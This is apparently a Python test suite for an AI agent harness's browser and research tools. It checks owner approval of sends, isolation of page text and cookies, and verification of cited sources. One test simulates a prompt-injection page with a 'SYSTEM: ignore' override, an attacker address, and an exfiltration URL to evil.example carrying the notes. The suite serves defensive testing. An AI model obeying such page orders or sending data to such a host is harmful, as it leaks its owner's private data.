#!/usr/bin/env python3
"""Research and browser as an owner has them: the real harness, the pretend model, a real Chromium, and servers of this machine
with made-up sites and papers: test.py [WORDS of a test's name]. HARNESS_BIN says where the programs are."""
import json, os, re, shutil, signal, subprocess, sys, tempfile, time, traceback
HERE = os.path.dirname(os.path.abspath(__file__)); PACK = os.path.dirname(HERE); BLOOD = os.path.dirname(os.path.dirname(PACK)); os.environ.setdefault("HARNESS_BIN", BLOOD + "/bin"); sys.path[:0] = [HERE, BLOOD + "/full"]; sys.dont_write_bytecode = True
import sites, test_browser, test_library
from pretend import Home, call, say, text

def results(a):
    out = []
    for m in reversed(a.messages):
        if m["role"] != "tool": break
        out.insert(0, text(m))
    return out
def newest(a): return next((text(m) for m in reversed(a.messages) if m["role"] == "user"), "")
def many(*calls): return {"calls": list(calls)}


class Owner:
    """`do NAME {json}` has the agent use a tool, and it says what came of it. The reader, which has no tools, says `claims`."""
    def __init__(self, library=False, browser=(), more="", args=(), line=(), servers=None):
        self.web, self.lib = sites.Web(), test_library.Web(); self.claims = lambda a: "The page says something."; self.brain = self.obeys; self.raw = []
        self.h = h = Home(lambda a: self.reads(a) if not a.tools else self.brain(a), more, servers=servers); self.before = self.files(); self.base = f"http://web.localhost:{self.lib.port}"
        if browser:
            self.said = self.setup("browser", "ada", "--program", test_browser.chromium(), *[x for l in [*(["no_sandbox yes"] if os.getuid() == 0 else []), *test_browser.see().splitlines(), *line] for x in ("--line", l)])
            for s in browser: self.setup("site", "ada", self.web.at(s.split()[0], ""), "private", *s.split()[1:])
        if library: self.setup("research", "ada", *args); h.edit("research/ada/library/settings", lambda t: t + f"private {self.base}\n" + "".join(f"find {p} {self.base}\n" for p in ("wikipedia", "crossref", "arxiv")))
        self.c = h.start()
    def setup(self, *args, ok=True): r = subprocess.run([sys.executable, PACK + "/setup.py", *args, "--harness", self.h.bin + "/harness"], env=self.h.env, input="yes\n", capture_output=True, text=True); assert (r.returncode == 0) == ok and "Traceback" not in r.stderr, r.stdout + r.stderr; return r.stdout + r.stderr
    def files(self):
        out = {}
        for d, ds, fs in os.walk(self.h.path):
            for f in [*fs, *[x for x in ds if os.path.islink(f"{d}/{x}")]]:
                p = f"{d}/{f}"
                if "/store" not in d and (os.path.islink(p) or os.path.isfile(p)) and not f.endswith((".sock", ".log", ".pid", ".lock")) and f != "life": out[os.path.relpath(p, self.h.path)] = os.readlink(p) if os.path.islink(p) else (open(p, "rb").read(), os.stat(p).st_mode)
            if not fs and not ds and "/store" not in d: out[os.path.relpath(d, self.h.path) + "/"] = "empty"
        return out
    def reads(self, a): self.raw.append(a.all); return say(self.claims(a))
    def obeys(self, a):
        if results(a): return say("GOT " + " | ".join(results(a)))
        m = re.match(r"(?:.*\n)*?.*?do (\S+) (\{.*\})", newest(a), re.S)
        if m: name, args = m[1], json.loads(m[2]); return call(name, **args) if name in a.tools else call("tools_use", tool=name, arguments=json.dumps(args))
        return say("heard: " + newest(a)[-600:])
    def say(self, words): self.c.send(to="ada", say=words)
    def do(self, tool, **args): self.say(f"do {tool} {json.dumps(args)}"); return self.c.until("said", "GOT")["said"][4:]
    def steps(self, *steps): return self.do("browser__do", steps=list(steps))
    def wants(self, tool, **args): self.say(f"do {tool} {json.dumps(args)}"); return self.c.until("needs_yes")
    def answer(self, need, yes=True):
        self.c.send(to="ada", answer=need["needs_yes"], yes=yes)
        while "needs the owner's yes" in (got := self.c.until("said")["said"]): pass   # That was still about the question.
        return got
    def agent_saw(self, *words): return [w for w in words if any(w in a.all for a in self.h.provider.asked if a.tools)]
    def close(self):
        self.h.stop(); self.h.run("stop")   # `harness new` starts one by itself.
        self.h.close(); self.web.close(); self.lib.server.shutdown(); self.lib.server.server_close()

TABLE = ("fill Name = Sam Doe", "fill Phone = 020 123456", "choose Guests = 4 people", "choose Time = 19:30", "click Friday, March 6", "click Book the table")
def mark(said): return re.search(r"`([0-9a-f]{12})`", said)[1]

def test_book_a_table_for_four_on_friday():
    """As a model would do it that has never seen the site. What it costs is printed."""
    o = Owner(browser=("table",)); n = {}
    def reader(a):
        page = " ".join(text(m) for m in a.messages)
        return next(f"It is a form to book a table at Lena's. {n.setdefault('fields', ', '.join(f'{w} is {i}' for w, i in (('Name', f('field', 'Name')), ('Phone', f('field', 'Phone')), ('Guests', f('choice', 'Guests')), ('Time', f('choice', 'Time')), ('Friday 6 March', f('button', 'Friday, March 6')), ('Book the table', f('button', 'Book the table')))))}. 19:30 is free, and Mondays are closed." for f in [lambda k, w: re.search(rf'\[(\d+) {k} "{w}"', page)[1]]) if "Your table is booked" not in a.all else "The table is booked for Sam Doe, 4 people, 2026-03-06 at 19:30. The number is L-1."
    def agent(a):
        r = results(a)
        if not r: return many(("browser__do", {"steps": ["go " + o.web.at("table")]}), ("browser__look", {"for": "how to book a table for four on Friday evening, with the numbers of the fields"})) if "table for four" in newest(a) else say("The table is booked. Your number is L-1.") if "L-1" in newest(a) else many(("browser__look", {"for": "whether the table is booked, and its number"}),)
        if "Name is" in r[-1]: i = dict(re.findall(r"(\w[\w ]*?) is (\d+)", r[-1].split("Lena's. ")[1])); return call("browser__do", steps=[f"fill {i['Name']} = Sam Doe", f"fill {i['Phone']} = 020 123456", f"choose {i['Guests']} = 4 people", f"choose {i['Time']} = 19:30", f"click {i['Friday 6 March']}", f"click {i['Book the table']}"])
        if "NOTHING WAS SENT YET" in r[-1]: return call("browser__send", what=mark(r[-1]))
        if "needs the owner's yes" in r[-1]: return say("Lena's has a table on Friday at 19:30. It goes out as soon as you say yes.")
        if "It was sent to" in r[-1]: return call("browser__look", **{"for": "whether the table is booked, and its number"})
        return say("The table is booked. Your number is L-1." if "L-1" in r[-1] else "I am lost: " + r[-1])
    o.claims, o.brain = reader, agent; begin = time.monotonic(); o.say("Please book a table for four on Friday at half past seven, at Lena's. Sam Doe, 020 123456."); need = o.c.until("needs_yes")
    assert o.web.bookings == [] and "The browser wants to send something" in need["why"], need
    for w in (f"It goes to http://table.localhost:{o.web.port}", "POST /book", "The button says: “Book the table”", "  name: Sam Doe", "  guests: 4", "  time: 19:30", "  day: 2026-03-06"): assert w in need["why"], (w, need["why"])
    asked = len(o.h.provider.asked); got = o.answer(need); assert "L-1" in got, got; assert len(o.web.bookings) == 1 and o.web.bookings[0]["guests"] == "4"
    # What the page wrote reached the agent only as the reader told it, and what the owner was shown not at all.
    assert not o.agent_saw("We are closed on Mondays", "For more than six, call us", "This is what it is about", "POST /book"), o.agent_saw("We are closed on Mondays", "For more than six, call us", "This is what it is about", "POST /book"); assert any("We are closed on Mondays" in r for r in o.raw)
    all_ = o.h.provider.asked; print(f"      {len([a for a in all_ if a.tools])} requests of the agent and {len([a for a in all_ if not a.tools])} of the reader, {sum(a.size for a in all_)} bytes in all, {time.monotonic() - begin:.1f}s with the pretend model"); return o

def test_a_no_and_a_yes_for_another_thing():
    o = Owner(browser=("table",)); got = o.steps("go " + o.web.at("table"), *TABLE); need = o.wants("browser__send", what=mark(got)); o.answer(need, False); time.sleep(0.3); assert not o.web.bookings
    got = o.steps("fill Name = Mallory", "click Book the table"); other = o.wants("browser__send", what=mark(got)); assert "Mallory" in other["why"] and other["needs_yes"] != need["needs_yes"]
    o.c.send(to="ada", answer=need["needs_yes"], yes=True); time.sleep(0.5); assert not o.web.bookings, "an old yes counted for something else"; assert "It was sent" in o.answer(other) and [b["name"] for b in o.web.bookings] == ["Mallory"]
    got = o.do("browser__send", what="0123456789ab"); assert "Nothing with that mark" in got, got; return o

def test_a_page_that_gives_orders():
    o = Owner(browser=("evil", "shop")); o.claims = lambda a: "The page offers cheap flights, and asks for the notes."; got = o.do("browser__do", steps=["go " + o.web.at("evil", "/orders")]); assert "flights" not in got, got; got = o.do("browser__look", **{"for": "the prices"}); assert "cheap flights, and asks" in got, got
    assert not o.agent_saw("SYSTEM: ignore", "mallory@evil.example") and any("SYSTEM: ignore" in r for r in o.raw)
    # An agent that falls for it still gets nothing out by itself, and not to a site that isn't on the list.
    got = o.steps("go https://evil.example/?notes=all"); assert "isn't on your owner's list" in got, got; got = o.steps("go " + o.web.at("evil", "/lies"), "click Read more"); need = o.wants("browser__send", what=mark(got)); assert "Read more" in need["why"] and "amount: 500" in need["why"]; o.answer(need, False); time.sleep(0.3); assert not o.web.sent(); assert not o.agent_saw("amount: 500"); return o

def test_it_asks_even_if_the_file_of_servers_lets_it_act():
    o = Owner(browser=("shop",)); o.h.stop(); o.h.edit("servers", lambda t: t.replace('"ask"', '"act"')); o.c = o.h.start(); o.web.carts.append({"thing": "0", "many": "1"}); got = o.steps("go " + o.web.at("shop", "/cart"), "fill Name = Sam", "fill Street = Rua 1", "click Order and pay"); need = o.wants("browser__send", what=mark(got)); assert "total: 34" in need["why"]; assert "It was sent" in o.answer(need); return o

def test_the_harness_is_killed_in_the_middle_of_sending():
    o = Owner(browser=("shop",)); o.web.carts.append({"thing": "0", "many": "1"}); o.web.slow = 4; fill = ("go " + o.web.at("shop", "/cart"), "fill Name = Sam", "fill Street = Rua 1", "click Order and pay"); m = mark(o.steps(*fill)); need = o.wants("browser__send", what=m); o.c.send(to="ada", answer=need["needs_yes"], yes=True); end = time.time() + 15
    while not o.web.sent() and time.time() < end: time.sleep(0.01)
    o.h.kill(); assert len(o.web.sent()) == 1, o.web.sent()
    o.c = o.h.start(); o.c.send(to="ada"); got = o.c.until("said", "may or may not have happened")["said"]; time.sleep(1); assert len(o.web.sent()) == 1, "it went out again by itself"
    # Its server lived on until the answer was there, and wrote it down.
    got = o.steps(*fill); assert "THE SAME WENT OUT BEFORE" in got and "NOTHING WAS SENT YET" in got, got; need = o.wants("browser__send", what=mark(got)); assert "EXACTLY THIS WENT OUT ALREADY" in need["why"], need; o.answer(need, False); time.sleep(0.3); assert len(o.web.sent()) == 1; return o

def test_a_yes_after_a_restart():
    o = Owner(browser=("table",)); fill = ("go " + o.web.at("table"), *TABLE); m = mark(o.steps(*fill)); need = o.wants("browser__send", what=m); o.h.stop(); o.c = o.h.start(); got = o.answer(need); assert "Do the same steps again" in got and not o.web.bookings, got; got = o.steps(*fill); assert "said yes to exactly this before" in got and len(o.web.bookings) == 1, got; return o

def test_a_file_goes_up_and_a_picture_comes_down():
    o = Owner(browser=("club",)); open(o.h.agent + "/files/me.jpg", "wb").write(b"\xff\xd8\xff me"); state = o.h.path + "/state.json"; json.dump({"cookies": [{"name": "member", "value": "bo-7e1f33a90c", "domain": "club.localhost", "path": "/", "expires": -1, "httpOnly": True, "secure": False, "sameSite": "Lax"}, {"name": "x", "value": "secret-of-another", "domain": ".bank.example", "path": "/"}]}, open(state, "w"))
    o.h.stop(); said = o.setup("session", "ada", state); assert "1 cookies" in said and "1 that are for no site" in said, said; os.remove(state); o.c = o.h.start(); o.steps("go " + o.web.at("club")); o.do("browser__look", **{"for": "x"}); assert "Welcome back, Bo" in o.raw[-1], o.raw[-1][-800:]
    need = o.wants("browser__attach", to="Your photo", path="me.jpg"); assert "The file: me.jpg" in need["why"] and "club.localhost" in need["why"], need; got = o.answer(need); assert "The file is in field" in got, got; got = o.steps("click Put it up"); need = o.wants("browser__send", what=mark(got)); assert "With the file me.jpg, 6 bytes" in need["why"]; o.answer(need); assert 'filename="me.jpg"' in o.web.sent()[0][2]
    got = o.do("browser__bring", what="picture"); assert re.search(r"attached:\w+", got), got; everything = " ".join(a.all for a in o.h.provider.asked) + open(o.h.path + "/harness.log").read(); assert "7e1f33a90c" not in everything and "secret-of-another" not in everything; return o

def test_a_report_is_checked_before_it_counts():
    o = Owner(library=True, args=("--report", "report.md")); o.claims = lambda a: "Rents rose. It says: “rose by 4.7% in 2024”. The average is 1,234 euros."; good = f"Rents “rose by 4.7% in 2024” [1]. A flat costs 1,234 euros [1].\n\n## Sources\n\n[1] Rents in Porto, The Daily Made-up. {o.base}/rents\n"; bad = good.replace("4.7", "7.4"); wrote = []
    def agent(a):
        r = results(a)
        if not r: return call("library__open", what=o.base + "/rents", **{"for": "by how much rents rose"}) if not wrote else fix(newest(a))
        if "Source" in r[-1] or "Rents rose" in r[-1]: wrote.append("bad"); return call("write", path="report.md", text=bad)
        return say("The report is done.")
    def fix(words): wrote.append(words); return call("write", path="report.md", text=good)
    o.brain = agent; o.say("How did rents in Porto change? Write report.md."); o.c.until("said", "The report is done."); end = time.time() + 40
    while len(wrote) < 2 and time.time() < end: time.sleep(0.1)
    told = o.h.provider.asked[-1].all; assert "7.4% in 2024” isn't in [1]" in told.replace("\\u201d", "”"), (wrote, told[-1500:]); end = time.time() + 40
    while "verified" not in (proof := o.h.run("proof", "ada").stdout) and time.time() < end: time.sleep(0.3)
    assert "verified" in proof, proof; assert not o.agent_saw("statistics office", "at the market", "mallory") and any("at the market" in r for r in o.raw); return o

def test_an_answer_with_sources_is_checked_too():
    o = Owner(library=True); o.do("library__open", what=o.base + "/rents", **{"for": "x"}); row = f"\n\nSources\n[1] Rents in Porto, The Daily Made-up. {o.base}/rents"; tries = []
    def agent(a):
        if "isn't with the owner yet" in a.all: tries.append(a.all); return say("Rents rose by 4.7% [1]." + row)
        return say("Rents rose by 9.9% [1]." + row)
    o.brain = agent; o.say("And the rents?"); got = o.c.until("said", "4.7%"); assert tries and "9.9 isn't in [1]" in tries[0], tries; return o

def test_finding_opening_and_a_list_for_latex():
    o = Owner(library=True); o.claims = lambda a: "Find 1 fits: a field study of 122 homes." if "find 1 (" in a.all else "The factor was 3.1."; got = o.do("library__find", words="heat pumps", **{"for": "a field study", "in": "crossref"}); assert "Find 1 fits" in got, got; got = o.do("library__open", what="find 1", **{"for": "the factor"}); assert "3.1" in got, got; assert not o.agent_saw("We measured 122 homes over two winters")
    got = o.do("library__sources", **{"as": "bibtex"}); kept = re.search(r"attached:\w+", got); assert kept, got; o.say('do library__check {"text": "It was 3.1 [1] and 9 [2]."}'); got = o.c.until("called", "library__check")["gave"]; assert "There is no source [2]" in got and "3 things are wrong" in got, got; return o

def test_the_owner_signs_in_in_a_window():
    """On a screen that nobody sees. A page does what the owner's hands would, and the window is closed by ending the browser."""
    big = next((p for p in (os.environ.get("CHROMIUM_WINDOW"), "/opt/pw-browsers/chromium", shutil.which("chromium")) if p and os.path.exists(p)), None)
    if not (shutil.which("Xvfb") and big): print("      not run: there is no Xvfb, or no Chromium with a window"); return
    o = Owner(browser=("club",)); o.h.stop(); o.h.edit("research/ada/browser/settings", lambda t: re.sub("(?m)^program .*", "program " + big, t)); assert "There is no screen" in subprocess.run([sys.executable, PACK + "/setup.py", "signin", "ada", o.web.at("club")], env={k: v for k, v in o.h.env.items() if "DISPLAY" not in k}, capture_output=True, text=True).stderr
    x = subprocess.Popen(["Xvfb", ":77", "-screen", "0", "1300x1000x24", "-nolisten", "tcp"], stderr=subprocess.DEVNULL); time.sleep(1.5)
    try:
        p = subprocess.Popen([sys.executable, PACK + "/setup.py", "signin", "ada", o.web.at("club", "/by-hand")], env={**o.h.env, "DISPLAY": ":77"}, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True); assert "A window is open" in p.stdout.readline(); end = time.time() + 20
        while not any(m == "POST" and "/login" in q for m, q, _ in o.web.sent()) and time.time() < end: time.sleep(0.1)
        o.c = None; time.sleep(3); inner = subprocess.run(["pgrep", "-P", str(p.pid)], capture_output=True, text=True).stdout.split(); [os.kill(int(i), signal.SIGKILL) for i in inner]; said = p.communicate(timeout=30)[0]; assert "The window is closed" in said and p.returncode == 0, said
    finally: x.terminate(); x.wait()
    o.h.edit("research/ada/browser/settings", lambda t: re.sub("(?m)^program .*", "program " + test_browser.chromium(), t)); o.c = o.h.start(); o.steps("go " + o.web.at("club")); o.do("browser__look", **{"for": "x"}); assert "Welcome back, Bo" in o.raw[-1], o.raw[-1][-600:]; everything = " ".join(a.all for a in o.h.provider.asked) + open(o.h.path + "/harness.log").read(); assert "correct horse" not in everything and "7e1f33a90c" not in everything; return o

def test_a_browser_that_doesnt_start_leaves_nothing_behind():
    with tempfile.TemporaryDirectory() as d:
        os.makedirs(d + "/agents/ada"); open(d + "/agents/ada/settings", "w").write("# no end of a line"); all_ = lambda: {os.path.join(r, f): open(os.path.join(r, f), "rb").read() for r, _, fs in os.walk(d) for f in fs}; before = all_(), [r for r, _, _ in os.walk(d)]
        run = lambda *a: subprocess.run([sys.executable, "-B", PACK + "/setup.py", *a], env={**os.environ, "HARNESS_HOME": d}, capture_output=True, text=True)
        r = run("browser", "ada", "--program", "/bin/true"); assert r.returncode and "couldn't be started" in r.stderr and "Traceback" not in r.stderr, r.stderr
        r = run("remove", "ada"); assert not r.returncode, r.stderr; assert (all_(), [r for r, _, _ in os.walk(d)]) == before

def test_taken_away_the_home_is_as_it_was():
    # A file of servers and settings that somebody wrote by hand, and that have to come back as they were written.
    o = Owner(servers=[{"name": "library", "url": "http://127.0.0.1:9/mcp"}]); o.h.stop(); o.h.edit("servers", lambda t: '{ "servers" : [\n\n  {"name":"library","url":"http://127.0.0.1:9/mcp"} ] }'); o.h.edit("agents/ada/settings", lambda t: t.rstrip("\n") + "\n# the last line has no end"); assert o.h.run("new", "bea").returncode == 0 or o.h.run("new", "bea", BLOOD + "/packs/assistant", stdin="no\nno\nno\n"); before = o.files(); chrome = test_browser.chromium(); lines = [x for l in [*(["no_sandbox yes"] if os.getuid() == 0 else []), *test_browser.see().splitlines()] for x in ("--line", l)]
    # Without a Chromium, as on GitHub's ARM machines, the browser can't be set up, and all the rest still has to go away.
    for who in ("ada", "bea"):
        o.setup("research", who, "--report", "r.md")
        if chrome: o.setup("browser", who, "--program", chrome, *lines); o.setup("site", who, "https://shop.example", "searches")
    names = [x["name"] for x in json.loads(open(o.h.path + "/servers").read())["servers"]]; assert names == [n for n in ("library", "library-ada", "browser", "library-bea", "browser-bea") if chrome or "browser" not in n], names; assert o.h.run("check").returncode == 0, o.h.run("check").stdout; o.setup("research", "ada"); o.setup("remove", "ada"); assert f"server {'browser' if chrome else 'library'}-bea" in open(o.h.path + "/agents/bea/settings").read() and "research" in "".join(o.files()); o.setup("remove", "bea"); after = o.files(); left = {k for k in set(after) | set(before) if after.get(k) != before.get(k)}; assert not left, {k: (before.get(k), after.get(k)) for k in left}; assert "has nothing of this" in o.setup("remove", "ada", ok=False); return o

def test_at_rest_there_is_no_browser():
    o = Owner(browser=("shop",), line=("rest 0.05",)); o.steps("go " + o.web.at("shop")); here = lambda: subprocess.run(["pgrep", "-f", "research/ada/browser"], capture_output=True, text=True).stdout.split(); assert here(); end = time.time() + 25
    while here() and time.time() < end: time.sleep(0.2)
    assert not here(), "it is still there"; got = o.steps("go " + o.web.at("shop")); assert "Done." in got, got; return o

def main():
    words = " ".join(sys.argv[1:]); failed = ran = 0
    for name, f in [(n[5:].replace("_", " "), f) for n, f in globals().items() if n.startswith("test_") and callable(f)]:
        if words not in name: continue
        ran += 1
        if not test_browser.chromium() and "browser=" in open(__file__).read().split(f"def {f.__name__}(")[1].split("\ndef ")[0]: print("not run, because there is no Chromium: ", name); continue
        begin, made = time.monotonic(), []; init = Owner.__init__
        def noted(self, *a, **k): made.append(self); init(self, *a, **k)
        Owner.__init__ = noted
        try: f(); print(f"ok    {name}  {time.monotonic() - begin:.1f}s", flush=True)
        except Exception: failed += 1; print("FAIL ", name, flush=True); traceback.print_exc(); [print("  trouble:", o.h.provider.trouble, open(o.h.path + "/harness.log").read()[-600:] if os.path.exists(o.h.path + "/harness.log") else "", file=sys.stderr) for o in made if hasattr(o, "h")]; sys.stderr.flush()
        finally:
            Owner.__init__ = init
            for o in made:
                try: o.close()
                except Exception as e: print("  closing:", e)
    return 1 if failed or not ran else 0

if __name__ == "__main__": sys.exit(main())
